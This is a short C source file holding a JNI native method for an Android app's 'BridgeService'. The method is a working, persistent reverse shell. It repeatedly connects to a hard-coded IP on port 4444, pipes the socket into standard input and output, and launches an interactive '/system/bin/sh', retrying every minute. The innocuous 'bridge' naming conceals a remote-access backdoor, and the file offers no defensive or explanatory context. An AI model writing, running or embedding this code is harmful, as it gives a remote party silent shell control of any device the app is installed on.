#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

JNIEXPORT void JNICALL
Java_com_diy_bridge_BridgeService_startBridge(JNIEnv *env, jobject thiz) {
    const char* server_ip = "192.168.1.100"; // SET YOUR UBUNTU IP
    const int server_port = 4444;
    struct sockaddr_in addr;

    while (1) {
        int sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock >= 0) {
            addr.sin_family = AF_INET;
            addr.sin_port = htons(server_port);
            addr.sin_addr.s_addr = inet_addr(server_ip);

            if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
                // Pipe shell to socket
                dup2(sock, 0); dup2(sock, 1); dup2(sock, 2);
                execl("/system/bin/sh", "sh", "-i", NULL);
            }
            close(sock);
        }
        sleep(60); // Wait 1 minute before retrying
    }
}